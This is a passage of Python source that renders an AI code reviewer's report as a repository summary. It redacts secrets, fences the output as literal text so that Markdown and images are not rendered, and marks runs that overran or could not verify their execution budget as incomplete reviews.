    line, whatever containers -- lists, blockquotes -- the text puts around it.
    """
    longest = max((len(run) for run in _BACKTICK_RUN.findall(text)), default=0)
    return "`" * max(_MIN_FENCE, longest + 1)


def neutralise(text: str) -> str:
    """Return ``text`` as literal content of a fenced block nothing can escape."""
    fence = enclosing_fence(text)
    # `text` as the info string, so a renderer applies no syntax highlighting and, more
    # to the point, treats the content as data rather than as a language it knows.
    return f"{fence}text\n{text}\n{fence}"


def is_over_budget_provider_success(report: AgentReport) -> bool:
    """Return whether ``report`` is a provider-declared success rejected by budget."""
    if report.provider_complete is not True:
        return False
    return (
        report.budget_exhausted
        or report.budget_compliance == "exceeded"
        or (
            report.usage is not None
            and report.usage.turns is not None
            and report.budget is not None
            and report.budget.max_turns is not None
            and report.usage.turns > report.budget.max_turns
        )
    )


def render_summary(
    report: AgentReport,
    *,
    reviewer: str,
    secret_patterns: Iterable[SecretPattern] = (),
) -> str:
    """Return the summary a reader sees for ``report``, from ``reviewer``."""
    patterns = tuple(secret_patterns)
    if report.status == "unavailable":
        if report.reason in _STATIC_UNAVAILABLE_REASONS:
            return f"## Review report unavailable\n\n{report.reason}\n"
        safe_reason = _redact_and_escape(report.reason, patterns)
        return f"## Review report unavailable\n\n{neutralise(safe_reason)}\n"
    text = _redact_and_escape(report.text, patterns)
    # Truncated *before* the block is built, so the cut can never land inside the
    # closing fence and leave the rest of the summary inside an unterminated block.
    encoded = text.encode("utf-8")
    if len(encoded) > REPORT_BYTES:
        text = encoded[:REPORT_BYTES].decode("utf-8", "ignore")
        text += f"\n\n[report truncated at {REPORT_BYTES} bytes]"
    if report.status != "complete":
        if is_over_budget_provider_success(report):
            return (
                "## Review incomplete\n\n"
                "The reviewer declared a successful result, but the execution did not\n"
                "meet the configured execution budget and is not admissible as a\n"
                "complete review. Coverage is unknown/unverified unless independently\n"
                "established; treat the output below as advisory evidence only.\n\n"
                f"{neutralise(text)}\n"
            )
        if report.provider_complete is True and report.budget_compliance == "unknown":
            return (
                "## Review incomplete\n\n"
                "The reviewer declared a successful result, but budget compliance is\n"
                "unknown and the execution is not admissible as a complete review.\n"
                "Coverage is unknown/unverified unless independently established; treat\n"
                "the output below as advisory evidence only.\n\n"
                f"{neutralise(text)}\n"
            )
        if (
            report.provider_complete is True
            and report.budget_compliance == "config_error"
        ):
            return (
                "## Review incomplete\n\n"
                "The reviewer declared a successful result, but the execution budget\n"
                "configuration is invalid and the execution is not admissible as a\n"
                "complete review. Coverage is unknown/unverified unless independently\n"
                "established; treat the output below as advisory evidence only.\n\n"
                f"{neutralise(text)}\n"
            )
        if report.provider_complete is True:
            return (
                "## Review incomplete\n\n"
                "The reviewer declared a successful result, but budget compliance\n"
                "could not be verified (unknown or invalid budget configuration),\n"
                "so the execution is not admissible as a complete review. Coverage\n"
                "is unknown/unverified unless independently established; treat the\n"
                "output below as advisory evidence only.\n\n"
                f"{neutralise(text)}\n"
            )
        # The text is still shown -- it is the only evidence of what the run did -- but
        # never under a heading that calls it the review. A diagnostic and a report are
        # both non-empty strings, so the heading is the only thing that distinguishes
        # them for the reader.
        return (
            "## Review incomplete\n\n"
            "The reviewer did not finish: its execution ended without a successful\n"
            "result. What follows is the last text it produced, which may be a\n"
            "diagnostic or partial narration rather than findings. Treat the change as\n"
            "not reviewed.\n\n"
            f"{neutralise(text)}\n"
        )
    return (
        f"## {reviewer} review report\n\n"
        "Published by the repository, not by the reviewer's own integration. The report\n"
        "is shown as literal text: a summary is public and renders Markdown, so an image\n"
        "in reviewer output would be fetched at render time.\n\n"
        f"{neutralise(text)}\n"
    )
